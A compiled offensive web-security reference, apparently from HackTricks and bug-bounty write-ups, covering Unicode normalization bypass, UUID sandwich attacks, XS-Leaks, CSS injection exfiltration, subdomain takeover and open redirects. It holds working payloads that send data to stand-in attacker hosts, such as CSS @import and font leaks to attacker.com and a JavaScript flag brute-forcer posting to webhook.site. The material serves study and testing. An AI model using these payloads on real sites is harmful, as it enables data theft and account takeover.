Depending on how the back-end/front-end behaves when it **receives weird Unicode characters**, an attacker might be able to **bypass protections and inject arbitrary ASCII metacharacters later**. The dangerous pattern is usually:

1. Input is validated in one representation
2. The application or database **implicitly converts / normalizes / re-encodes** it
3. The converted value becomes dangerous **after** validation

This can turn apparently harmless input into working payloads for **XSS, SQLi, path traversal/LFI, command injection, or logic bugs**.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Offensive testing notes

**Target:** N/A (reference: HACKTRICKS)

1. Try **fullwidth**, **modifier**, and other compatibility-like characters for `<`, `>`, `'`, `"`, `/`, `\`, `.`, `-`, `?`
2. Compare **pre-insert** and **post-read** values, not only the reflected request
3. Check whether the app uses **`VARCHAR` metadata + Unicode client input**
4. Probe both `'payload'` and `N'payload'`
5. Audit logic bugs caused by `*_CI_*` collations in addition to injection sinks
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Account / identifier collisions

**Target:** N/A (reference: HACKTRICKS)

A very common real-world pattern is **not** direct SQLi/XSS but **cross-endpoint normalization mismatches**:

1. **Signup / invite** accepts raw Unicode and stores it
2. **Login / password reset / admin search / SSO callback** canonicalizes with NFC/NFKC, `casefold()`, IDNA or a custom transliteration library
3. The uniqueness check, lookup or session binding hits the **wrong account**

When testing accounts, replay the **same logical identifier** through every flow using raw, lowercase, `casefold()`, NFC, NFKC, punycode and compatibility characters. Useful canaries are `K`, fullwidth forms, combining marks and soft hyphen. If one endpoint reflects/stores the raw value but another one matches a canonicalized version, you may have duplicate-account creation, password-reset confusion or zero-interaction ATO conditions.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Understanding Unicode and Normalization

**Target:** N/A (reference: HACKTRICKS)

Unicode normalization is a process that ensures different binary representations of characters are standardized to the same binary value. This process is crucial in dealing with strings in programming and data processing. The Unicode standard defines two types of character equivalence:

1. **Canonical Equivalence**: Characters are considered canonically equivalent if they have the same appearance and meaning when printed or displayed.
2. **Compatibility Equivalence**: A weaker form of equivalence where characters may represent the same abstract character but can be displayed differently.

There are **four Unicode normalization algorithms**: NFC, NFD, NFKC, and NFKD. Each algorithm employs canonical and compatibility normalization techniques differently. For a more in-depth understanding, you can explore these techniques on [Unicode.org](https://unicode.org/).

For offensive testing, **NFKC/NFKD** are usually the most interesting forms because they can fold **compatibility characters** (fullwidth symbols, superscripts, modifier letters, ligatures, etc.) into plain ASCII. Also, don't mix this with **homoglyph/confusable** detection: two strings can look identical to a human and still **not** normalize to the same bytes. For phishing/IDN lookalikes check [Homograph / Homoglyph Attacks](../../generic-methodologies-and-resources/phishing-methodology/homograph-attacks.md).
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Sandwich attack — Example

**Target:** N/A (reference: HACKTRICKS)

Imagine a web application that uses UUID v1 for generating password reset links. Here’s how an attacker might exploit this to gain unauthorized access:

1. **Initial Setup**:

- The attacker has control over two email accounts: \`attacker1@acme.com\` and \`attacker2@acme.com\`.
- The target's email account is \`victim@acme.com\`.

2. **Execution**:

- The attacker triggers a password reset for their first account (\`attacker1@acme.com\`) and receives a password reset link with a UUID, say \`99874128-7592-11e9-8201-bb2f15014a14\`.
- Immediately after, the attacker triggers a password reset for the victim's account (\`victim@acme.com\`) and then quickly for the second attacker-controlled account (\`attacker2@acme.com\`).
- The attacker receives a reset link for the second account with a UUID, say \`998796b4-7592-11e9-8201-bb2f15014a14\`.

3. **Analysis**:

- The attacker now has two UUIDs generated close in time (\`99874128\` and \`998796b4\`). Given the sequential nature of time-based UUIDs, the UUID for the victim's account will likely fall between these two values.

4. **Brute Force Attack:**

- The attacker uses a tool to generate UUIDs between these two values and tests each generated UUID by attempting to access the password reset link (e.g., \`https://www.acme.com/reset/\<generated-UUID>\`).
- If the web application does not adequately rate limit or block such attempts, the attacker can quickly test all possible UUIDs in the range.

5. **Access Gained:**

- Once the correct UUID for the victim's password reset link is discovered, the attacker can reset the victim's password and gain unauthorized access to their account.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## #ID + error + onload

**Target:** N/A (reference: HACKTRICKS)

- **Inclusion Methods**: Frames
- **Detectable Difference**: Page Content
- **More info**:
- **Summary**: If you can make the page error when the correct content is accessed and make it load correctly when any content is accessed, then you can make a loop to extract all the information without measuring the time.
- **Code Example**:

Suppose that you can **insert** the **page** that has the **secret** content **inside an Iframe**.

You can **make the victim search** for the file that contains "_**flag**_" using an **Iframe** (exploiting a CSRF for example). Inside the Iframe you know that the _**onload event**_ will be **executed always at least once**. Then, you can **change** the **URL** of the **iframe** but changing only the **content** of the **hash** inside the URL.

For example:

1. **URL1**: www.attacker.com/xssearch#try1
2. **URL2**: www.attacker.com/xssearch#try2

If the first URL was **successfully loaded**, then, when **changing** the **hash** part of the URL the **onload** event **won't be triggered** again. But **if** the page had some kind of **error** when **loading**, then, the **onload** event will be **triggered again**.

Then, you can **distinguish between** a **correctly** loaded page or page that has an **error** when is accessed.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Connection Pool

**Target:** N/A (reference: HACKTRICKS)

- **Inclusion Methods**: JavaScript Requests
- **Detectable Difference**: Timing (generally due to Page Content, Status Code)
- **More info**: [https://xsleaks.dev/docs/attacks/timing-attacks/connection-pool/](https://xsleaks.dev/docs/attacks/timing-attacks/connection-pool/)
- **Summary:** An attacker could lock all the sockets except 1, load the target web and at the same time load another page, the time until the last page is starting to load is the time the target page took to load.
- **Code Example**:

Browsers utilize sockets for server communication, but due to the limited resources of the operating system and hardware, **browsers are compelled to impose a limit** on the number of concurrent sockets. Attackers can exploit this limitation through the following steps:

1. Ascertain the browser's socket limit, for instance, 256 global sockets.
2. Occupy 255 sockets for an extended duration by initiating 255 requests to various hosts, designed to keep the connections open without completing.
3. Employ the 256th socket to send a request to the target page.
4. Attempt a 257th request to a different host. Given that all sockets are in use (as per steps 2 and 3), this request will be queued until a socket becomes available. The delay before this request proceeds provides the attacker with timing information about the network activity related to the 256th socket (the target page's socket). This inference is possible because the 255 sockets from step 2 are still engaged, implying that any newly available socket must be the one released from step 3. The time taken for the 256th socket to become available is thus directly linked to the time required for the request to the target page to complete.

For more info: [https://xsleaks.dev/docs/attacks/timing-attacks/connection-pool/](https://xsleaks.dev/docs/attacks/timing-attacks/connection-pool/)
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Download Detection

**Target:** N/A (reference: HACKTRICKS)

- **Inclusion Methods**: Frames, Pop-ups
- **Detectable Difference**: Headers
- **More info**: [https://xsleaks.dev/docs/attacks/navigations/#download-trigger](https://xsleaks.dev/docs/attacks/navigations/#download-trigger)
- **Summary:** An attacker can discern file downloads by leveraging iframes; continued accessibility of the iframe implies successful file download.
- **Code Example**: [https://xsleaks.dev/docs/attacks/navigations/#download-bar](https://xsleaks.dev/docs/attacks/navigations/#download-bar)

The `Content-Disposition` header, specifically `Content-Disposition: attachment`, instructs the browser to download content rather than display it inline. This behavior can be exploited to detect whether a user has access to a page that triggers a file download. In Chromium-based browsers, there are a few techniques to detect this download behavior:

1. **Download Bar Monitoring**:
   - When a file is downloaded in Chromium-based browsers, a download bar appears at the bottom of the browser window.
   - By monitoring changes in the window height, attackers can infer the appearance of the download bar, suggesting that a download has been initiated.
2. **Download Navigation with Iframes**:
   - When a page triggers a file download using the `Content-Disposition: attachment` header, it does not cause a navigation event.
   - By loading the content in an iframe and monitoring for navigation events, it's possible to check if the content disposition causes a file download (no navigation) or not.
3. **Download Navigation without Iframes**:
   - Similar to the iframe technique, this method involves using `window.open` instead of an iframe.
   - Monitoring navigation events in the newly opened window can reveal whether a file download was triggered (no navigation) or if the content is displayed inline (navigation occurs).

In scenarios where only logged-in users can trigger such downloads, these techniques can be used to indirectly infer the user's authentication state based on the browser's response to the download request.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## DiceCTF 2022 - carrot

**Target:** N/A (reference: HACKTRICKS)

1. Abuse CSRF
2. Occupy all the sockets but 1
3. Calibrate the response
4. Start bruteforcing by accessing the potential page with the flag
5. The potential page will be accessed and immediately an attackers controlled URL will also be accessed to check how much time both requests take.
6. POST form only possible for 2 minutes after cookies is created)
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## @import

**Target:** N/A (reference: HACKTRICKS)

The previous technique has some drawbacks, check the prerequisites. You either need to be able to **send multiple links to the victim**, or you need to be able to **iframe the CSS injection vulnerable page**.

However, there is another clever technique that uses **CSS `@import`** to improve the quality of the technique.

This was first showed by [**Pepe Vila**](https://vwzq.net/slides/2019-s3_css_injection_attacks.pdf) and it works like this:

Instead of loading the same page once and again with tens of different payloads each time (like in the previous one), we are going to **load the page just once and just with an import to the attackers server** (this is the payload to send to the victim):

```css
@import url("//attacker.com:5001/start?");
```

1. The import is going to **receive some CSS script** from the attackers and the **browser will load it**.
2. The first part of the CSS script the attacker will send is **another `@import` to the attackers server again.**
   1. The attackers server won't respond this request yet, as we want to leak some chars and then respond this import with the payload to leak the next ones.
3. The second and bigger part of the payload is going to be an **attribute selector leakage payload**
   1. This will send to the attackers server the **first char of the secret and the last one**
4. Once the attackers server has received the **first and last char of the secret**, it will **respond the import requested in the step 2**.
   1. The response is going to be exactly the same as the **steps 2, 3 and 4**, but this time it will try to **find the second char of the secret and then penultimate**.

The attacker will f**ollow that loop until it manages to leak completely the secret**.

You can find the original [**Pepe Vila's code to exploit this here**](https://gist.github.com/cgvwzq/6260f0f0a47c009c87b4d46ce3808231) or you can find almost the [**same code but commented here**.](#css-injection)

> [!TIP]
> The script will try to discover 2 chars each time (from the beginning and from the end) because the attribute selector allows to do things like:
>
> ```css
> /* value^= matches the beginning of the value */
> input[value^="0"] {
>  --s0: url(http://localhost:5001/leak?pre=0);
> }
>
> /* value$=  to match the ending of the value*/
> input[value$="f"] {
>  --e0: url(http://localhost:5001/leak?post=f);
> }
> ```
>
> This allows the script to leak the secret faster.

> [!WARNING]
> Sometimes the script **doesn't detect correctly that the prefix + suffix discovered is already the complete flag** and it will continue forwards (in the prefix) and backwards (in the suffix) and at some point it will hang.\
> No worries, just check the **output** because **you can see the flag there**.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Prerequisites for CSS Injection

**Target:** N/A (reference: HACKTRICKS)

For the CSS Injection technique to be effective, certain conditions must be met:

1. **Payload Length**: The CSS injection vector must support sufficiently long payloads to accommodate the crafted selectors.
2. **CSS Re-evaluation**: You should have the ability to frame the page, which is necessary to trigger the re-evaluation of CSS with newly generated payloads.
3. **External Resources**: The technique assumes the ability to use externally hosted images. This might be restricted by the site's Content Security Policy (CSP).
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Error based XS-Search

**Target:** N/A (reference: HACKTRICKS)

**Reference:** [CSS based Attack: Abusing unicode-range of @font-face ](https://mksben.l0.cm/2015/10/css-based-attack-abusing-unicode-range.html), [Error-Based XS-Search PoC by @terjanq](https://twitter.com/terjanq/status/1180477124861407234)

The overall intention is to **use a custom font from a controlled endpoint** and ensure that **text (in this case, 'A') is displayed with this font only if the specified resource (`favicon.ico`) cannot be loaded**.

```html
<!DOCTYPE html>
<html>
  <head>
    <style>
      @font-face {
        font-family: poc;
        src: url(http://attacker.com/?leak);
        unicode-range: U+0041;
      }

#poc0 {
        font-family: "poc";
      }
    </style>
  </head>
  <body>
    <object id="poc0" data="http://192.168.0.1/favicon.ico">A</object>
  </body>
</html>
```

1. **Custom Font Usage**:

- A custom font is defined using the `@font-face` rule within a `<style>` tag in the `<head>` section.
   - The font is named `poc` and is fetched from an external endpoint (`http://attacker.com/?leak`).
   - The `unicode-range` property is set to `U+0041`, targeting the specific Unicode character 'A'.

2. **Object Element with Fallback Text**:
   - An `<object>` element with `id="poc0"` is created in the `<body>` section. This element tries to load a resource from `http://192.168.0.1/favicon.ico`.
   - The `font-family` for this element is set to `'poc'`, as defined in the `<style>` section.
   - If the resource (`favicon.ico`) fails to load, the fallback content (the letter 'A') inside the `<object>` tag is displayed.
   - The fallback content ('A') will be rendered using the custom font `poc` if the external resource cannot be loaded.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Styling Scroll-to-Text Fragment

**Target:** N/A (reference: HACKTRICKS)

The **`:target`** pseudo-class is employed to select an element targeted by a **URL fragment**, as specified in the [CSS Selectors Level 4 specification](https://drafts.csswg.org/selectors-4/#the-target-pseudo). It's crucial to understand that `::target-text` doesn't match any elements unless the text is explicitly targeted by the fragment.

A security concern arises when attackers exploit the **Scroll-to-text** fragment feature, allowing them to confirm the presence of specific text on a webpage by loading a resource from their server through HTML injection. The method involves injecting a CSS rule like this:

```css
:target::before {
  content: url(target.png);
}
```

In such scenarios, if the text "Administrator" is present on the page, the resource `target.png` gets requested from the server, indicating the text's presence. An instance of this attack can be executed through a specially crafted URL that embeds the injected CSS alongside a Scroll-to-text fragment:

```
http://127.0.0.1:8081/poc1.php?note=%3Cstyle%3E:target::before%20{%20content%20:%20url(http://attackers-domain/?confirmed_existence_of_Administrator_username)%20}%3C/style%3E#:~:text=Administrator
```

Here, the attack manipulates HTML injection to transmit the CSS code, aiming at the specific text "Administrator" through the Scroll-to-text fragment (`#:~:text=Administrator`). If the text is found, the indicated resource is loaded, inadvertently signaling its presence to the attacker.

For mitigation, the following points should be noted:

1. **Constrained STTF Matching**: Scroll-to-text Fragment (STTF) is designed to match only words or sentences, thereby limiting its capability to leak arbitrary secrets or tokens.
2. **Restriction to Top-level Browsing Contexts**: STTF operates solely in top-level browsing contexts and does not function within iframes, making any exploitation attempt more noticeable to the user.
3. **Necessity of User Activation**: STTF requires a user-activation gesture to operate, meaning exploitations are feasible only through user-initiated navigations. This requirement considerably mitigates the risk of attacks being automated without user interaction. Nevertheless, the blog post's author points out specific conditions and bypasses (e.g., social engineering, interaction with prevalent browser extensions) that might ease the attack's automation.

Awareness of these mechanisms and potential vulnerabilities is key for maintaining web security and safeguarding against such exploitative tactics.

For more information check the original report: [https://www.secforce.com/blog/new-technique-of-stealing-data-using-css-and-scroll-to-text-fragment-feature/](https://www.secforce.com/blog/new-technique-of-stealing-data-using-css-and-scroll-to-text-fragment-feature/)

You can check an [**exploit using this technique for a CTF here**](https://gist.github.com/haqpl/52455c8ddfec33aeefb468301d70b6eb).
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Text node exfiltration (I): ligatures <a href="#text-node-exfiltration-i-ligatures" id="text-node-exfiltration-i-ligatures"></a>

**Target:** N/A (reference: HACKTRICKS)

**Reference:** [Wykradanie danych w świetnym stylu – czyli jak wykorzystać CSS-y do ataków na webaplikację](https://sekurak.pl/wykradanie-danych-w-swietnym-stylu-czyli-jak-wykorzystac-css-y-do-atakow-na-webaplikacje/)

The technique described involves extracting text from a node by exploiting font ligatures and monitoring changes in width. The process involves several steps:

1. **Creation of Custom Fonts**:

- SVG fonts are crafted with glyphs having a `horiz-adv-x` attribute, which sets a large width for a glyph representing a two-character sequence.
   - Example SVG glyph: `<glyph unicode="XY" horiz-adv-x="8000" d="M1 0z"/>`, where "XY" denotes a two-character sequence.
   - These fonts are then converted to woff format using fontforge.

2. **Detection of Width Changes**:

- CSS is used to ensure that text does not wrap (`white-space: nowrap`) and to customize the scrollbar style.
   - The appearance of a horizontal scrollbar, styled distinctly, acts as an indicator (oracle) that a specific ligature, and hence a specific character sequence, is present in the text.
   - The CSS involved:
     ```css
     body {
       white-space: nowrap;
     }
     body::-webkit-scrollbar {
       background: blue;
     }
     body::-webkit-scrollbar:horizontal {
       background: url(http://attacker.com/?leak);
     }
     ```

3. **Exploit Process**:

- **Step 1**: Fonts are created for pairs of characters with substantial width.
   - **Step 2**: A scrollbar-based trick is employed to detect when the large width glyph (ligature for a character pair) is rendered, indicating the presence of the character sequence.
   - **Step 3**: Upon detecting a ligature, new glyphs representing three-character sequences are generated, incorporating the detected pair and adding a preceding or succeeding character.
   - **Step 4**: Detection of the three-character ligature is carried out.
   - **Step 5**: The process repeats, progressively revealing the entire text.

4. **Optimization**:
   - The current initialization method using `<meta refresh=...` is not optimal.
   - A more efficient approach could involve the CSS `@import` trick, enhancing the exploit's performance.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Text node exfiltration (II): leaking the charset with a default font (not requiring external assets) <a href="#text-node-exfiltration-ii-leaking-the-charset-with-a-default-font" id="text-node-exfiltration-ii-leaking-the-charset-with-a-default-font"></a>

**Target:** N/A (reference: HACKTRICKS)

**Reference:** [PoC using Comic Sans by @Cgvwzq & @Terjanq](https://demo.vwzq.net/css2.html)

This trick was released in this [**Slackers thread**](https://www.reddit.com/r/Slackers/comments/dzrx2s/what_can_we_do_with_single_css_injection/). The charset used in a text node can be leaked **using the default fonts** installed in the browser: no external -or custom- fonts are needed.

The concept revolves around utilizing an animation to incrementally expand a `div`'s width, allowing one character at a time to transition from the 'suffix' part of the text to the 'prefix' part. This process effectively splits the text into two sections:

1. **Prefix**: The initial line.
2. **Suffix**: The subsequent line(s).

The transition stages of the characters would appear as follows:

**C**\
ADB

**CA**\
DB

**CAD**\
B

**CADB**

During this transition, the **unicode-range trick** is employed to identify each new character as it joins the prefix. This is achieved by switching the font to Comic Sans, which is notably taller than the default font, consequently triggering a vertical scrollbar. This scrollbar's appearance indirectly reveals the presence of a new character in the prefix.

Although this method allows the detection of unique characters as they appear, it does not specify which character is repeated, only that a repetition has occurred.

> [!TIP]
> Basically, the **unicode-range is used to detect a char**, but as we don't want to load an external font, we need to find another way.\
> When the **char** is **found**, it's **given** the pre-installed **Comic Sans font**, which **makes** the char **bigger** and **triggers a scroll bar** which will **leak the found char**.

Check the code extracted from the PoC:

```css
/* comic sans is high (lol) and causes a vertical overflow */
@font-face {
  font-family: has_A;
  src: local("Comic Sans MS");
  unicode-range: U+41;
  font-style: monospace;
}
@font-face {
  font-family: has_B;
  src: local("Comic Sans MS");
  unicode-range: U+42;
  font-style: monospace;
}
@font-face {
  font-family: has_C;
  src: local("Comic Sans MS");
  unicode-range: U+43;
  font-style: monospace;
}
@font-face {
  font-family: has_D;
  src: local("Comic Sans MS");
  unicode-range: U+44;
  font-style: monospace;
}
@font-face {
  font-family: has_E;
  src: local("Comic Sans MS");
  unicode-range: U+45;
  font-style: monospace;
}
@font-face {
  font-family: has_F;
  src: local("Comic Sans MS");
  unicode-range: U+46;
  font-style: monospace;
}
@font-face {
  font-family: has_G;
  src: local("Comic Sans MS");
  unicode-range: U+47;
  font-style: monospace;
}
@font-face {
  font-family: has_H;
  src: local("Comic Sans MS");
  unicode-range: U+48;
  font-style: monospace;
}
@font-face {
  font-family: has_I;
  src: local("Comic Sans MS");
  unicode-range: U+49;
  font-style: monospace;
}
@font-face {
  font-family: has_J;
  src: local("Comic Sans MS");
  unicode-range: U+4a;
  font-style: monospace;
}
@font-face {
  font-family: has_K;
  src: local("Comic Sans MS");
  unicode-range: U+4b;
  font-style: monospace;
}
@font-face {
  font-family: has_L;
  src: local("Comic Sans MS");
  unicode-range: U+4c;
  font-style: monospace;
}
@font-face {
  font-family: has_M;
  src: local("Comic Sans MS");
  unicode-range: U+4d;
  font-style: monospace;
}
@font-face {
  font-family: has_N;
  src: local("Comic Sans MS");
  unicode-range: U+4e;
  font-style: monospace;
}
@font-face {
  font-family: has_O;
  src: local("Comic Sans MS");
  unicode-range: U+4f;
  font-style: monospace;
}
@font-face {
  font-family: has_P;
  src: local("Comic Sans MS");
  unicode-range: U+50;
  font-style: monospace;
}
@font-face {
  font-family: has_Q;
  src: local("Comic Sans MS");
  unicode-range: U+51;
  font-style: monospace;
}
@font-face {
  font-family: has_R;
  src: local("Comic Sans MS");
  unicode-range: U+52;
  font-style: monospace;
}
@font-face {
  font-family: has_S;
  src: local("Comic Sans MS");
  unicode-range: U+53;
  font-style: monospace;
}
@font-face {
  font-family: has_T;
  src: local("Comic Sans MS");
  unicode-range: U+54;
  font-style: monospace;
}
@font-face {
  font-family: has_U;
  src: local("Comic Sans MS");
  unicode-range: U+55;
  font-style: monospace;
}
@font-face {
  font-family: has_V;
  src: local("Comic Sans MS");
  unicode-range: U+56;
  font-style: monospace;
}
@font-face {
  font-family: has_W;
  src: local("Comic Sans MS");
  unicode-range: U+57;
  font-style: monospace;
}
@font-face {
  font-family: has_X;
  src: local("Comic Sans MS");
  unicode-range: U+58;
  font-style: monospace;
}
@font-face {
  font-family: has_Y;
  src: local("Comic Sans MS");
  unicode-range: U+59;
  font-style: monospace;
}
@font-face {
  font-family: has_Z;
  src: local("Comic Sans MS");
  unicode-range: U+5a;
  font-style: monospace;
}
@font-face {
  font-family: has_0;
  src: local("Comic Sans MS");
  unicode-range: U+30;
  font-style: monospace;
}
@font-face {
  font-family: has_1;
  src: local("Comic Sans MS");
  unicode-range: U+31;
  font-style: monospace;
}
@font-face {
  font-family: has_2;
  src: local("Comic Sans MS");
  unicode-range: U+32;
  font-style: monospace;
}
@font-face {
  font-family: has_3;
  src: local("Comic Sans MS");
  unicode-range: U+33;
  font-style: monospace;
}
@font-face {
  font-family: has_4;
  src: local("Comic Sans MS");
  unicode-range: U+34;
  font-style: monospace;
}
@font-face {
  font-family: has_5;
  src: local("Comic Sans MS");
  unicode-range: U+35;
  font-style: monospace;
}
@font-face {
  font-family: has_6;
  src: local("Comic Sans MS");
  unicode-range: U+36;
  font-style: monospace;
}
@font-face {
  font-family: has_7;
  src: local("Comic Sans MS");
  unicode-range: U+37;
  font-style: monospace;
}
@font-face {
  font-family: has_8;
  src: local("Comic Sans MS");
  unicode-range: U+38;
  font-style: monospace;
}
@font-face {
  font-family: has_9;
  src: local("Comic Sans MS");
  unicode-range: U+39;
  font-style: monospace;
}
@font-face {

…
Root cause: N/A (reference technique, no target context)
```

> Source: HackTricks

---

## LESS Code Injection: Local File Read, SSRF & RCE — Exploitation

**Target:** N/A (reference: HACKTRICKS)

1. Identify a parameter that is directly embedded inside a stylesheet string processed by the LESS engine (e.g. `?param=` in SugarCRM).
2. Close the current statement and inject new directives.  The most common primitives are:
   * `;`  – terminates the previous declaration.
   * `}`  – closes the previous block (if required).
3. Use `@import (inline) '<URL>';` to read arbitrary resources.
4. Optionally bracket the import with **markers** (`data:` URIs) to extract the fetched content from the compiled CSS.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Basic Example

**Target:** N/A (reference: HACKTRICKS)

Server-side code that will try `${guess}` as a flag prefix:

```javascript
app.get("/guessing", function (req, res) {
  let guess = req.query.guess
  let page = `<html>
                <head>
                    <script>
                            function foo() {
                                // If not the flag this will be executed
                                window.parent.foo()
                            }
                        </script>
                    <script src="https://axol.space/search?query=${guess}&hint=foo()"></script>
                </head>
                hello2
                </html>`
  res.send(page)
})
```

Main page that generates iframes to the previous `/guessing` page to test each possibility:

```html
<html>
  <head>
    <script>
      let candidateIsGood = false
      let candidate = ""
      let flag = "bi0sctf{"
      let guessIndex = -1

let flagChars =
        "_0123456789abcdefghijklmnopqrstuvwxyz}ABCDEFGHIJKLMNOPQRSTUVWXYZ"

// this will get called from our iframe IF the candidate is WRONG
      function foo() {
        candidateIsGood = false
      }

timerId = setInterval(() => {
        if (candidateIsGood) {
          flag = candidate
          guessIndex = -1
          fetch("https://webhook.site/<yours-goes-here>?flag=" + flag)
        }

// Start with true and change to false if the guess is wrong
        candidateIsGood = true
        guessIndex++
        if (guessIndex >= flagChars.length) {
          fetch("https://webhook.site/<yours-goes-here>")
          return
        }
        let guess = flagChars[guessIndex]
        candidate = flag + guess
        let iframe = `<iframe src="/guessing?guess=${encodeURIComponent(
          candidate
        )}"></iframe>`
        hack.innerHTML = iframe
      }, 500)
    </script>
  </head>
  hello
  
</html>
```

The attacker logic is:

1. Start every candidate as "good".
2. Load the target response as a script.
3. If the response executes `window.parent.foo()`, mark the candidate as wrong.
4. If no callback fires, keep the candidate and continue brute-forcing.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Why this works

**Target:** N/A (reference: HACKTRICKS)

1. The vulnerable page exposes a `preview` operation that writes sanitized HTML into `innerHTML` **without** changing the real note contents.
2. The payload `<img name="enable_experimental_features">` **DOM-clobbers** `window.enable_experimental_features`, so the hidden `search()` feature stops returning early.
3. A correct guess makes `search()` do much more work than a miss: substring checks, repeated DOM appends with `<mark>`, and extra rendering for the results panel.
4. The attacker posts the `search` request, yields with `await sleep(1)`, and then uses `performance.now()` to see how late the timer resumes. A large delay means the victim branch was expensive.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Types

**Target:** N/A (reference: HACKTRICKS)

1. **Static JavaScript** - This represents the conventional form of XSSI.
2. **Static JavaScript with Authentication** - This type is distinct because it requires authentication to access.
3. **Dynamic JavaScript** - Involves JavaScript that dynamically generates content.
4. **Non-JavaScript** - Uses content that is not intended to be JavaScript but is nevertheless interpreted or exposed by a script inclusion primitive.

**The following information summarizes the scip Labs XSSI taxonomy.**
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Chatbot Penetration Test - HTML Injection, Stored XSS, CSRF and Unrestricted Upload

**Target:** Internal application with a chatbot (penetration test)

1. Map the chatbot: unauthenticated chat with the bot, authenticated chat with other users, file upload with format restrictions.
2. Send HTML (<h1>, <b>) in a chat message - it renders instead of being escaped (HTML injection).
3. Send a JavaScript payload - it persists in chat history and executes for every user who opens the conversation (stored XSS).
4. Inject hidden forms/links into messages; when a user clicks them, requests are submitted with their session (CSRF).
5. Upload files past the format restriction to exhaust server resources (unrestricted upload).
Root cause: Chat messages were stored and rendered as HTML without sanitisation, and the upload endpoint enforced format restrictions only on the client.

> Source: https://medium.com/@tusharpuri6/peeling-back-the-layers-exploring-critical-security-flaws-in-chatbot-systems-940e14d62ac6

---

## Subdomain Takeover via a Dangling CNAME to a Deprovisioned Third-Party Service ($500)

**Target:** bug bounty program subdomain

**Severity/Bounty:** $500

1. Enumerate subdomains: `subfinder -d target.com`.
2. Resolve and probe each host (HTTP + common ports) looking for third-party 'not found / unclaimed' pages.
3. Identify subdomains whose CNAME still points at a deprovisioned SaaS resource (GitHub Pages, Heroku, etc.).
4. Register/claim the same resource name on the third-party service and publish a page.
5. Confirm the trusted subdomain now serves attacker content — usable for phishing and cookie-scope attacks on the parent domain.
Root cause: The subdomain kept a CNAME to a third-party service whose resource had been deleted, so whoever re-registers the resource name controls content served from the trusted subdomain.

> Source: https://medium.com/@D2Cy/how-i-found-a-subdomain-takeover-bug-and-earned-a-500-bounty-0edc139fe994

---

## Open Redirect via the redirect Parameter Using a Single-Slash URL ($1,000)

**Target:** unnamed program sign-in page

**Severity/Bounty:** $1,000

1. Find the `redirect` parameter on the sign-in page (it defaulted to the account settings page).
2. Test external redirects; the common `https://evil.com` form was blocked.
3. Use the scheme-relative form without the double slash: `/sign-in?redirect=https:evil.com`.
4. Confirm the browser navigates to the external host — accepted as a $1,000 open redirect.
Root cause: The redirect parameter was used for navigation without validating that the target was a same-origin URL; the parser accepted `https:evil.com` as an absolute external URL.

> Source: https://medium.com/@mdnafeed3/find-open-redirect-in-just-2-min-1000-c527bb3e65fb

---

## Open Redirect via the redirect-uri Parameter in an OAuth Registration Request

**Target:** example.com (BBP target)

1. Browse the site and register through the OAuth registration flow with Burp capturing traffic.
2. Inspect the registration request — it carries a `redirect-uri` parameter.
3. Send it to Repeater and set `redirect-uri=https://www.google.com`; the server answers 200.
4. Confirm with a Burp Collaborator/attacker host that the browser is sent to the external URL, and use it as the PoC.
Root cause: The registration request's redirect-uri parameter was used for the post-registration redirect without an allowlist, so any external URL was accepted.

> Source: https://medium.com/@keroayman77/how-i-get-open-redirect-vulnerability-in-bbp-6006e5a34602

---

## Unrestricted /s/auth Endpoint Allows Arbitrary Content Hosting on a University Domain

**Target:** Dublin City University (YesWeHack)

**Severity/Bounty:** EUR 100

1. Crawl the target and enumerate directories: `/home`, `/features`, `/s/auth`.
2. Open `/s/auth` — it accepts arbitrary content from unauthenticated users.
3. Upload an HTML page (e.g. a PoC page) and confirm it is served from the university's domain.
4. Use the hosted page for phishing/credential-harvesting under the trusted origin and report.
Root cause: The `/s/auth` endpoint accepted arbitrary content and served it as web pages, giving an unauthenticated attacker a hosting surface on the university's domain.

> Source: https://medium.com/@trffnsec/how-i-found-a-100-bug-at-dcu-from-not-applicable-to-cashing-in-2e58699a8faa

---

## Subdomain Takeover Candidates on Dangling CloudFront / msidentity Records ($1,000)

**Target:** bug bounty program (scope allowed reporting only, no actual takeover)

**Severity/Bounty:** $1,000

1. Enumerate subdomains: `subfinder -d target.com | httpx -mc 404`.
2. Review the 404/error pages manually for third-party service fingerprints (CloudFront, msidentity.com, GitHub Pages, etc.).
3. For each candidate, confirm the DNS record still points at the third-party service and that the resource is unclaimed — do NOT claim it if the program forbids takeover.
4. Document the dangling CNAME, the third-party error page and the claimability, and explain why it is a takeover rather than informational.
5. Escalate with the program's own policy wording when triage marks it N/A.
Root cause: Subdomains still pointed at deprovisioned third-party resources (CloudFront distributions / msidentity tenants), leaving the hostnames claimable by anyone who registers the matching resource.

> Source: https://medium.com/lucky-vulnerabilities/possible-subdomain-takeovers-gives-me-1000-dollars-9f3ad682ddce

---

## Broken Link Hijacking — Claiming an Abandoned Corporate Twitter Handle

**Target:** Accenture subdomain / Twitter

1. Review the company's website/social links for profiles that no longer resolve.
2. Click the Twitter link: it leads to an inactive page, meaning the handle was deleted or never claimed.
3. Attempt to register the exact handle on Twitter — the registration succeeds.
4. The reclaimed account is now linked from the company's trusted domain, enabling impersonation/phishing.
5. Report the broken link and the claimed handle (do not use it maliciously).
Root cause: The company kept linking to a social-media handle that had been abandoned/deleted, so anyone could register the handle and inherit traffic from the trusted domain.

> Source: https://medium.com/@anonymousshetty2003/how-i-hijacked-an-abandoned-twitter-account-and-why-broken-link-hijacking-matters-0128e0f562c8

---

## Open Redirect / OIDC Code Theft via the redirect_uri Parameter on a Login Page ($1,500)

**Target:** private HackerOne program (account.private.com)

